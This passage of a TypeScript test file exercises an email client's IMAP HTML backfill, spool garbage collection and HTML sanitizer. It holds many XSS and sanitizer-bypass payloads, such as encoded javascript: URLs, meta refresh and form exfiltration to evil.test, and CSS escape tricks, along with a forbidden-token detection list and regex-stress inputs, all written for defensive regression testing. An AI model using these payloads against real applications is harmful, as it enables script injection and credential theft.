      const m901 = check1.query("SELECT id, text_content, content_json, provider_timestamp FROM messages WHERE id = 901").get() as any;
      expect(m901.text_content).toBe("Backfilled clean body");
      expect(m901.provider_timestamp).toBe("2023-09-20T08:00:00.000Z");
      const cj901 = JSON.parse(m901.content_json);
      expect(cj901.htmlVersion).toBe(2);
      expect(cj901.hasHtml).toBe(true);
      expect(cj901.cidMap["icon1@binance.com"]).toMatch(/^attachments-spool\/[0-9a-f]{64}\.png$/);
      const conv501 = check1.query("SELECT last_message_at FROM channel_conversations WHERE id = 501").get() as any;
      expect(conv501.last_message_at).toBe("2023-09-20T08:00:00.000Z");
      const metaFlag = check1.query("SELECT value FROM app_metadata WHERE key = ?").get(`email.html_v2_backfilled.${accId}`) as any;
      expect(metaFlag?.value).toBe("1");
      const totalBefore = (check1.query("SELECT COUNT(*) AS c FROM messages").get() as any).c;
      const attBefore = (check1.query("SELECT COUNT(*) AS c FROM message_attachments WHERE message_id = 901").get() as any).c;
      expect(totalBefore).toBe(2);
      expect(attBefore).toBe(1);
      check1.close();

      // 2b. Simulate another legacy row on UID 102 (downgrade its content_json to v1) and run explicit backfillHtml:true TWICE!
      const rw2 = new Database(join(dataDir, "rustsale.db"));
      rw2.exec(`UPDATE messages SET content_json = '{"subject":"Legacy HTML Backfill #2"}', text_content = 'old v1' WHERE provider_message_id = '<bf-msg-2@vendor.test>';`);
      rw2.close();

      const bfPass1 = await worker.call("email.syncNow", { accountId: accId, backfillHtml: true, backfillLimit: 200 });
      expect(bfPass1.err).toBeUndefined();
      expect(bfPass1.ok.backfilledMessages).toBe(1);
      expect(bfPass1.ok.fetchedMessages).toBe(0);

      const bfPass2 = await worker.call("email.syncNow", { accountId: accId, backfillHtml: true, backfillLimit: 200 });
      expect(bfPass2.err).toBeUndefined();
      expect(bfPass2.ok.backfilledMessages).toBe(0);
      expect(bfPass2.ok.fetchedMessages).toBe(0);

      const check2 = new Database(join(dataDir, "rustsale.db"), { readonly: true });
      expect((check2.query("SELECT COUNT(*) AS c FROM messages").get() as any).c).toBe(2); // 0 duplicate messages!
      expect((check2.query("SELECT COUNT(*) AS c FROM message_attachments WHERE message_id = 901").get() as any).c).toBe(1); // 0 duplicate attachments!
      const m102 = check2.query("SELECT text_content, content_json FROM messages WHERE provider_message_id = '<bf-msg-2@vendor.test>'").get() as any;
      expect(m102.text_content).toBe("Explicit Backfill Body #2");
      expect(JSON.parse(m102.content_json).htmlVersion).toBe(2);
      check2.close();

      // 2c. Large mailbox test: 3,200 UIDs in * SEARCH (> 15 KB single line!) -> backfillLimit: 5 fetches ONLY newest 5 UIDs (3196..3200)!
      const bigUids: number[] = [];
      for (let u = 1; u <= 3200; u++) bigUids.push(u);
      imap.extraSearchUids = bigUids;
      for (let u = 3196; u <= 3200; u++) {
        imap.addMail(
          u,
          [
            `From: big${u}@example.org`,
            "To: bf@rsale.test",
            `Subject: Big Mailbox Mail ${u}`,
            "Date: Fri, 22 Sep 2023 12:00:00 UTC",
            `Message-ID: <big-${u}@example.org>`,
            "MIME-Version: 1.0",
            "Content-Type: text/html; charset=UTF-8",
            "",
            `<p>Big mailbox message ${u}</p>`,
            "",
          ].join("\r\n"),
        );
      }
      // Advance DB cursor to 3200 so only backfillLimit controls the window
      const rw3 = new Database(join(dataDir, "rustsale.db"));
      rw3.exec(`UPDATE email_accounts SET last_uid = 3200 WHERE channel_account_id = ${accId};`);
      rw3.close();

      imap.fetchedUids = [];
      const bigRes = await worker.call("email.syncNow", { accountId: accId, backfillHtml: true, backfillLimit: 5 });
      expect(bigRes.err).toBeUndefined();
      expect(imap.fetchedUids).toEqual([3196, 3197, 3198, 3199, 3200]);
      expect(bigRes.ok.fetchedMessages).toBe(5);
    } finally {
      await worker.stop();
      await imap.stop();
    }
  });

  test("3. daemon_storage: email-html-spool included in storage.summary AND Orphan GC keeps live/inflight/symlink & cleans expired orphan", async () => {
    const dataDir = join(tmpRoot, "case3-storage");
    mkdirSync(dataDir, { recursive: true });

    // Initialize canonical schema via rsale-rul-worker
    const w0 = new NdjsonClient(workerBin, [], {}, dataDir);
    try {
      const o = await w0.call("db.open", { path: "rustsale.db", mode: "rw" });
      expect(o.ok?.h).toBeGreaterThan(0);
      await w0.call("db.close", { h: o.ok.h });
    } finally {
      await w0.stop();
    }

    const htmlDir = join(dataDir, "email-html-spool");
    mkdirSync(htmlDir, { recursive: true, mode: 0o700 });

    const liveName = `${sha256Hex("live-html-580")}.html`;
    const orphanOldName = `${sha256Hex("orphan-old-580")}.html`;
    const orphanFreshName = `${sha256Hex("orphan-fresh-580")}.html`;
    const symlinkName = `${sha256Hex("symlink-580")}.html`;
    const outsideSecret = join(tmpRoot, "daemon-gc-outside-secret.html");

    const liveBytes = Buffer.alloc(1234, 65);
    const oldBytes = Buffer.alloc(2345, 66);
    const freshBytes = Buffer.alloc(3456, 67);

    writeFileSync(join(htmlDir, liveName), liveBytes);
    writeFileSync(join(htmlDir, orphanOldName), oldBytes);
    writeFileSync(join(htmlDir, orphanFreshName), freshBytes);
    writeFileSync(outsideSecret, "KEEP_ME_OUTSIDE");
    symlinkSync(outsideSecret, join(htmlDir, symlinkName));

    // Age live file & expired orphan past inflight guard (3600s > 600s); keep fresh orphan recent!
    const oldTime = new Date(Date.now() - 3600 * 1000);
    utimesSync(join(htmlDir, liveName), oldTime, oldTime);
    utimesSync(join(htmlDir, orphanOldName), oldTime, oldTime);

    const db = new Database(join(dataDir, "rustsale.db"));
    db.exec(`
      INSERT INTO channel_accounts (id, channel, provider_account_key, display_name, enabled, connection_status, created_at, updated_at)
      VALUES (1, 'email', 'email:gc@rsale.test', 'GC Acc', 1, 'connected', '2026-12-01T00:00:00Z', '2026-12-01T00:00:00Z');
      INSERT INTO channel_conversations (id, channel_account_id, external_thread_id, kind, title, created_at, updated_at)
      VALUES (10, 1, 'peer@test|hi', 'email_thread', 'Hi', '2026-12-01T00:00:00Z', '2026-12-01T00:00:00Z');
      INSERT INTO messages (id, conversation_id, direction, content_type, text_content, content_json, status, ingested_at)
      VALUES (100, 10, 'inbound', 'text', 'Live HTML', '{"htmlSpoolPath":"email-html-spool/${liveName}","hasHtml":true,"htmlVersion":2}', 'received', '2026-12-01T00:00:00Z');
    `);
    db.close();

    // 3a. Run daemon with GC DISABLED first to verify storage.summary counts all 3 regular files in email-html-spool/
    const dSum = new NdjsonClient(
      daemonBin,
      ["--desktop", "--data-dir", dataDir, "--port", "0", "--worker-bin", workerBin],
      { RSALE_GC_DISABLED: "1", RSALE_MAINT_DISABLED: "1" },
    );
    try {
      const info = await dSum.call("daemon.info", {}, "daemon");
      expect(info.ok?.mode).toBe("primary");
      const sum = await dSum.call("storage.summary", {}, "daemon");
      expect(sum.err).toBeUndefined();
      expect(sum.ok.categories.media.fileCount).toBe(3);
      expect(sum.ok.categories.media.bytes).toBe(1234 + 2345 + 3456);
      expect(sum.ok.categories.media.redownloadableCount).toBe(0);
      expect(sum.ok.totalBytes).toBe(
        sum.ok.categories.database.bytes +
          sum.ok.categories.media.bytes +
          sum.ok.categories.thumbs.bytes +
          sum.ok.categories.scraperProfiles.bytes +
          sum.ok.categories.otherCache.bytes,
      );
    } finally {
      await dSum.stop();
    }

    // 3b. Run daemon with GC ENABLED (inflight guard = 600s) -> cleans ONLY orphanOldName!
    const dGc = new NdjsonClient(
      daemonBin,
      ["--desktop", "--data-dir", dataDir, "--port", "0", "--worker-bin", workerBin],
      { RSALE_GC_DISABLED: "0", RSALE_GC_INFLIGHT_SEC: "600", RSALE_MAINT_DISABLED: "1" },
    );
    try {
      const info = await dGc.call("daemon.info", {}, "daemon");
      expect(info.ok?.mode).toBe("primary");

      expect(existsSync(join(htmlDir, liveName))).toBe(true);
      expect(existsSync(join(htmlDir, orphanFreshName))).toBe(true);
      expect(existsSync(join(htmlDir, orphanOldName))).toBe(false);
      expect(lstatSync(join(htmlDir, symlinkName)).isSymbolicLink()).toBe(true);
      expect(readFileSync(outsideSecret, "utf8")).toBe("KEEP_ME_OUTSIDE");

      const sumAfter = await dGc.call("storage.summary", {}, "daemon");
      expect(sumAfter.err).toBeUndefined();
      expect(sumAfter.ok.categories.media.fileCount).toBe(2);
      expect(sumAfter.ok.categories.media.bytes).toBe(1234 + 3456);
    } finally {
      await dGc.stop();
    }
  });
  test("4. R2 regression (B3/B4/N3): bogus-comment/meta zero-click, entity-encoded style, CSS backslash escapes, nested url(), bare numeric entities & control chars never reach the spool", async () => {
    const dataDir = join(tmpRoot, "case4-r2");
    mkdirSync(dataDir, { recursive: true });
    createBaseDb(dataDir).close();

    const imap = new SimpleMockImap("user@rsale.test", "secret-pass-580");
    const imapPort = await imap.start();

    const payloads: Array<{ id: string; html: string; keep: string[] }> = [
      {
        // B3: `<!x ">` is a bogus comment that ends at the FIRST '>' (quotes are irrelevant)
        id: "b3-bogus",
        keep: ["KEEP_B3A"],
        html:
          '<p>KEEP_B3A</p><!x "> <script>window.pwn=1</script><img src=x onerror=alert(1)>' +
          '<meta http-equiv=refresh content="0;url=https://evil.test/r">' +
          '<a href="&#106;avascript:alert(1)">L1</a>' +
          '<img src="data:image/svg+xml,<svg onload=alert(2)>">' +
          '<form action=https://evil.test/steal><input name=pw>',
      },
      {
        // B3: zero-click meta refresh hidden behind a bogus comment + quoted '>' (quote left open at EOF)
        id: "b3-zero-click",
        keep: ["KEEP_B3B"],
        html:
          "<p>KEEP_B3B</p><!x \"> <meta name='>' http-equiv='refresh' content='0;url=https://evil.test/zero-click' a=\">",
      },
      {
        // B3: every <meta> goes, with or without http-equiv; same quote trick with a closed quote
        id: "b3-meta",
        keep: ["KEEP_B3C", "KEEP_B3D"],
        html:
          "<p>KEEP_B3C</p><meta name='>' http-equiv='refresh' content='0;url=https://evil.test/zc2' a=\"x\">" +
          '<meta name="viewport" content="width=device-width"><meta charset="utf-8"><p>KEEP_B3D</p><!DOCTYPE html><![CDATA[ x ]]>',
      },
      {
        // B4.1: HTML entities inside style="..." are decoded before the CSS sanitizer runs
        id: "b4-style-entity",
        keep: ["KEEP_B4A", "color:red"],
        html:
          '<p style="position&#58;fixed;top:0">KEEP_B4A</p>' +
          '<p style="behavior&#58;url(x.htc);color:red">B</p>' +
          '<p style="width:expr&#101;ssion(alert(1));color:blue">C</p>' +
          '<p style="position&#x3a;absolute">D</p>' +
          '<p style="position&colon;fixed">E</p>' +
          '<p style="pos&amp;#105;tion:fixed">F</p>' +
          '<p style="background:url(&#106;avascript:alert(9))">G</p>',
      },
      {
        // B4.2: CSS backslash escapes + nested parens in url()
        id: "b4-css-escape",
        keep: ["KEEP_B4B", "color:navy"],
        html:
          "<p>KEEP_B4B</p><style>.a{pos\\69tion: fixed; color:green} \\40import url(https://evil.test/i.css);" +
          " .b{background-image:url(javascript:alert(2)); color:navy} .c{p\\osition:fixed} .d{position\\3a fixed}" +
          " .e{beh\\61vior:url(x.htc)} .f{expr\\65ssion(alert(3))} .g{background:url(javascript\\3a alert(4))}" +
          " .h{pos\\000069tion:absolute}</style>" +
          '<p style="pos\\69tion:fixed;\\40import;color:green">S</p>',
      },
      {
        // B4.3: numeric references without the closing ';'
        id: "b4-bare-numeric",
        keep: ["https://ok.example/p"],
        html:
          '<a href="&#106avascript:alert(1)">N1</a><a href="&#x6a&#x61vascript:alert(2)">N2</a>' +
          '<img src="&#x6a;avascript:alert(3)"><a href="jav&#9ascript:alert(4)">N4</a>' +
          '<a href="&#0000106avascript:alert(5)">N5</a><a href="https://ok.example/p">KEEP_B4C</a>',
      },
      {
        // N3: control characters (entities + raw) never reach the spool (no tofu boxes)
        id: "n3-ctl",
        keep: ["KEEP_N3", "ok"],
        html: "<p>KEEP_N3 &#x8;&#8;&#0;&#127;&#x9F;&#150 &#x1;&#x1F; ok \x08\x01\x7f\u0085 end</p>",
      },
      {
        // RS #589 N1: <style> inside <svg>/<math> is parsed as markup by browsers; SVG <animate>/<set> can set javascript: URLs
        id: "589-foreign",
        keep: ["KEEP_F1", "KEEP_F2"],
        html:
          "<p>KEEP_F1</p><svg><style><img src=x onerror=alert(1)></style></svg>" +
          '<math><style><meta http-equiv=refresh content="0;url=https://evil.test/m"></style></math>' +
          '<svg><a><animate attributeName=href values="javascript:alert(2)"/><set attributeName=href to="javascript:alert(3)"/></a></svg>' +
          "<p>KEEP_F2</p>",
      },
      {
        // RS #589 N1: tag openers are blanked inside every <style> block; media range syntax survives
        id: "589-style-lt",
        keep: ["KEEP_L1", "color:teal", "(width<=600px)"],
        html: '<p>KEEP_L1</p><style>.k{content:"<img src=x></p><<b>";color:teal}@media (width<=600px){.k{color:red}}</style>',
      },
      {
        // RS #589 N2: `--!>` ends a comment, so the mail after it is kept (and still sanitized)
        id: "589-bang-comment",
        keep: ["KEEP_C1"],
        html: "<!-- a --!><p>KEEP_C1</p><!-- b --!><script>alert(4)</script>",
      },
      {
        // RS #589 B1: Word/Outlook wrap the stylesheet in CDO/CDC (`<!-- -->`); the first rule must survive
        id: "589-style-cdo",
        keep: ["KEEP_W1", ".k{color:teal}", ".j{color:navy}"],
        html: "<p>KEEP_W1</p><style><!--\n.k{color:teal}\n.j{color:navy}\n--></style>",
      },
      {
        id: "589-style-cdo-media",
        keep: ["KEEP_W2", "@media all{.k{color:teal}"],
        html: "<p>KEEP_W2</p><style><!-- @media all{.k{color:teal} .j{color:navy}} --></style>",
      },
      // RS #589 M1: an end tag hidden in an attribute must not close a raw-text element early (inert marker only)
      ...["textarea", "title", "xmp", "noembed", "noframes"].map((el) => ({
        id: `589-rawtext-${el}`,
        keep: ["KEEP_R"],
        html:
          `<p>KEEP_R</p><${el}><img title="</${el}><img data-m1>"></${el}>` +
          `<${el}><p style='font-family:"</${el}><img data-m1>"'>s</p></${el}>`,
      })),
      // RS #589 B2: a stray quote (not right after `=`) is a plain character to a browser and must not swallow the mail
      ...(
        [
          ["extra-dq", '<td width="10"">'],
          ["extra-sq", "<td width='10''>"],
          ["tail-dq", '<td width=10">'],
          ["bare-name", "<td nowrap'>"],
          ["extra-href", '<td><a href="https://ok.example/x"">'],
          ["name-quote", '<td "width=10>'],
          ["unquoted-eq-quote", '<td data-u=a?q=">'],
          ["spaced-eq", '<td width = "1>0"">'],
          ["slash-quote", '<td /">'],
          ["double-eq", '<td width=="10">'],
        ] as const
      ).map(([name, opener]) => ({
        id: `589-stray-${name}`,
        keep: ["KEEP_S1", "KEEP_S2"],
        html: `<table><tr>${opener}KEEP_S1</td></tr></table><p class="z">KEEP_S2</p>`,
      })),
      {
        // RS #589: a quote inside an attribute NAME is not a quote to a browser, so the name must not be echoed
        id: "589-attr-name",
        keep: ["KEEP_Q"],
        // the `>` right after that quote really ends the <p> tag, so <img> is a real tag and goes through the filter
        html: '<p "><img data-m1 onerror=alert(1)>">KEEP_Q</p>',
      },
      {
        // RS #589 B3: `<` before a space or a digit is plain text, as in a browser, so no words are lost
        id: "589-raw-lt",
        keep: ["<p>Giá &lt; 500k gọi 0909123456</p>", "<p>I &lt;3 you</p>"],
        html: "<p>Giá < 500k gọi 0909123456</p><p>I <3 you</p>",
      },
      // RS #602: <script>/<style> content is raw text, so a tag name inside it neither opens nor closes anything
      {
        id: "602-script-string",
        keep: ["KEEP_T1", "KEEP_T2"],
        html: '<p>KEEP_T1</p><script>var a = "<style>", b = "<!--", c = "</div>";</script><p>KEEP_T2</p>',
      },
      {
        // `</script>` inside `<!-- <script> ... -->` does not end the script, as in a browser
        id: "602-script-escaped",
        keep: ["KEEP_T1", "KEEP_T2"],
        html: "<p>KEEP_T1</p><script><!--\nw('<script></script>SMUGGLED_602')\n--></script><p>KEEP_T2</p>",
      },
      {
        id: "602-style-raw",
        keep: ["KEEP_T1", "KEEP_T2", '.k{content:"'],
        html: '<p>KEEP_T1</p><style>.k{content:"<a x=\'</styles><script>"}</style><p>KEEP_T2</p>',
      },
      {
        id: "602-empty-names",
        keep: ["KEEP_T1", "&lt;/</p>", "&lt;?</p>"],
        html: "<p>KEEP_T1 </</p><p><?</p>",
      },
      {
        id: "602-css-url",
        keep: ["KEEP_T1", "url(url(a)", "url(https://ok.example/b.png)"],
        html:
          "<p>KEEP_T1</p><style>.a{x:url(url(a)}.b{background:url(https://ok.example/b.png)}" +
          ".c{background:url(a url( ' java\tscript:alert(1)' ) b)}</style>",
      },
    ];

    payloads.forEach((p, k) => {
      const raw = [
        `From: attacker${k}@evil.example`,
        "To: user@rsale.test",
        `Subject: R2 ${p.id}`,
        "Date: Wed, 23 Dec 2026 10:00:00 +0700",
        `Message-ID: <r2-${p.id}@evil.example>`,
        "MIME-Version: 1.0",
        "Content-Type: text/html; charset=UTF-8",
        "Content-Transfer-Encoding: base64",
        "",
        Buffer.from(p.html, "utf8").toString("base64"),
        "",
      ].join("\r\n");
      imap.addMail(k + 1, raw);
    });

    const worker = new NdjsonClient(emailBin, ["--data-dir", dataDir, "--secret-store", "file", "--stdio"]);
    try {
      const saved = await worker.call("email.save", {
        fromEmail: "user@rsale.test",
        fromName: "User RSale",
        smtpHost: "127.0.0.1",
        smtpPort: 2525,
        smtpSecurity: "NONE",
        smtpUsername: "user@rsale.test",
        password: "secret-pass-580",
        imapEnabled: true,
        imapHost: "127.0.0.1",
        imapPort,
        imapSecurity: "NONE",
        imapUsername: "user@rsale.test",
      });
      expect(saved.err).toBeUndefined();
      // one sync fetches a bounded chunk of mails (and may run beside a background sync), so sync until all are stored
      const stored = () => {
        const probe = new Database(join(dataDir, "rustsale.db"), { readonly: true });
        const n = (probe.query("SELECT count(*) AS n FROM messages WHERE provider_message_id LIKE '<r2-%'").get() as any).n;
        probe.close();
        return n as number;
      };
      for (let round = 0; round < 12 && stored() < payloads.length; round++) {
        const syncRes = await worker.call("email.syncNow", { accountId: saved.ok.channelAccountId });
        expect(syncRes.err).toBeUndefined();
      }
      expect(stored()).toBe(payloads.length);

      const db = new Database(join(dataDir, "rustsale.db"), { readonly: true });
      const forbidden = [
        "<script", "window.pwn", "onerror", "onload", "onclick", "<form", "<meta", "http-equiv", "javascript:", "vbscript:",
        "data:image/svg+xml", "position:fixed", "position: fixed", "position:absolute", "position: absolute", "@import",
        "behavior", "expression", "evil.test", "alert(", "none)", "&#x8;", "&#8;", "&#0;", "&#127", "&#x9f", "&#150",
        "&#x1;", "&#x1f", "<!", "&#106", "&#x6a",
      ];
      const spools: Record<string, string> = {};
      for (const p of payloads) {
        const row = db.query("SELECT content_json FROM messages WHERE provider_message_id = ?").get(`<r2-${p.id}@evil.example>`) as any;
        expect(row).toBeTruthy();
        const cj = JSON.parse(row.content_json);
        expect(cj.hasHtml).toBe(true);
        expect(cj.htmlSpoolPath).toMatch(/^email-html-spool\/[0-9a-f]{64}\.html$/);
        const html = readFileSync(join(dataDir, cj.htmlSpoolPath), "utf8");
        spools[p.id] = html;
        if (p.id.startsWith("589-stray-")) {
          const text = String((db.query("SELECT text_content FROM messages WHERE provider_message_id = ?").get(`<r2-${p.id}@evil.example>`) as any).text_content);
          for (const keep of p.keep) expect(text, `${p.id}: clean text must keep ${keep}`).toContain(keep);
        }
        const lower = html.toLowerCase();
        for (const bad of forbidden) {
          expect(lower.includes(bad), `${p.id}: spool must not contain ${JSON.stringify(bad)}\n${html}`).toBe(false);
        }
        // no C0/DEL/C1 control characters at all (tofu boxes)
        expect(/[\x00-\x08\x0b\x0e-\x1f\x7f-\x9f]/.test(html), `${p.id}: control char in spool`).toBe(false);
        for (const keep of p.keep) {
          expect(html.includes(keep), `${p.id}: spool must keep ${JSON.stringify(keep)}\n${html}`).toBe(true);
        }
      }
      // benign link survives, dangerous hrefs lose only the attribute
      expect(spools["b4-bare-numeric"]).toContain('<a href="https://ok.example/p">KEEP_B4C</a>');
      expect(spools["589-style-lt"]).not.toMatch(/<(img|b>|\/p>\s*<<)/i);
      // the first rule is still the first thing in the stylesheet (a leftover `!--` would swallow it)
      expect(spools["589-style-cdo"]).toMatch(/<style>\s*\.k\{/);
      expect(spools["589-style-cdo-media"]).toMatch(/<style>\s*@media all\{/);
      expect(spools["589-attr-name"]).toContain("<img data-m1>");
      for (const el of ["textarea", "title", "xmp", "noembed", "noframes"]) {
        const out = spools[`589-rawtext-${el}`]!;
        // only the two real end tags remain, and no smuggled markup is left as markup
        expect(out.match(new RegExp(`</${el}(?=[\\s/>])`, "gi"))?.length, out).toBe(2);
        expect(out, out).not.toMatch(/<img[\s/]+data-m1/i);
      }
      // RS #589 B3: the plain-text fallback keeps the same words
      // RS #602: the plain-text fallback keeps the words after a script that mentions a tag, and no script source
      for (const id of ["602-script-string", "602-script-escaped", "602-style-raw"]) {
        const row = db.query("SELECT text_content FROM messages WHERE provider_message_id = ?").get(`<r2-${id}@evil.example>`) as any;
        expect(String(row.text_content), id).toContain("KEEP_T2");
        expect(String(row.text_content), id).not.toContain("SMUGGLED_602");
      }
      expect(spools["602-script-escaped"]).not.toContain("SMUGGLED_602");
      const rawLt = db.query("SELECT text_content FROM messages WHERE provider_message_id = ?").get("<r2-589-raw-lt@evil.example>") as any;
      expect(rawLt.text_content).toContain("Giá < 500k gọi 0909123456");
      expect(rawLt.text_content).toContain("I <3 you");
      // the style element can never be closed early by a decoded CSS escape
      expect(spools["b4-css-escape"].match(/<\/style>/gi)?.length).toBe(1);
      db.close();
    } finally {
      await worker.stop();
      await imap.stop();
    }
  });

  // RS #602: each of these kept the worker busy for tens of seconds at this size; all are linear now (well under 1 s).
  test("5. crafted HTML cannot occupy the sanitizer (RS #602)", async () => {
    const dataDir = join(tmpRoot, "data-602");
    mkdirSync(dataDir, { recursive: true });
    createBaseDb(dataDir).close();
    const imap = new SimpleMockImap("user@rsale.test", "secret-pass-580");
    const imapPort = await imap.start();
    const size = 512 * 1024;
    const fill = (unit: string) => unit.repeat(Math.ceil(size / unit.length)).slice(0, size);
    const bodies = [
      "<style>" + fill("<"),
      "<svg><style>" + fill("<"),
      fill("</"),
      fill('<a x=">" '),
      "<style>" + fill("url("),
    ];
    bodies.forEach((body, k) => {
      imap.addMail(
        k + 1,
        [
          "From: attacker@evil.example",
          "To: user@rsale.test",
          `Subject: 602 ${k}`,
          "Date: Wed, 23 Dec 2026 10:00:00 +0700",
          `Message-ID: <r602-${k}@evil.example>`,
          "MIME-Version: 1.0",
          "Content-Type: text/html; charset=UTF-8",
          "Content-Transfer-Encoding: base64",
          "",
          Buffer.from("<p>KEEP_602</p>" + body).toString("base64").replace(/.{76}/g, "$&\r\n"),
          "",
        ].join("\r\n"),
      );
    });
    const worker = new NdjsonClient(emailBin, ["--data-dir", dataDir, "--secret-store", "file", "--stdio"]);
    try {
      const started = performance.now();
      const saved = await worker.call("email.save", {
        fromEmail: "user@rsale.test",
        fromName: "User RSale",
        smtpHost: "127.0.0.1",
        smtpPort: 2525,
        smtpSecurity: "NONE",
        smtpUsername: "user@rsale.test",
        password: "secret-pass-580",
        imapEnabled: true,
        imapHost: "127.0.0.1",
        imapPort,
        imapSecurity: "NONE",
        imapUsername: "user@rsale.test",
      });
      expect(saved.err).toBeUndefined();
      const stored = () => {
        const probe = new Database(join(dataDir, "rustsale.db"), { readonly: true });
        const n = (probe.query("SELECT count(*) AS n FROM messages WHERE text_content LIKE '%KEEP_602%'").get() as any).n;
        probe.close();
        return n as number;
      };
      for (let round = 0; round < 12 && stored() < bodies.length; round++) {
        const syncRes = await worker.call("email.syncNow", { accountId: saved.ok.channelAccountId }, undefined, 15_000);
        expect(syncRes.err).toBeUndefined();
      }
      expect(stored()).toBe(bodies.length);
      expect(performance.now() - started).toBeLessThan(15_000);
    } finally {
      await worker.stop();
      await imap.stop();
    }
  }, 30_000);
});
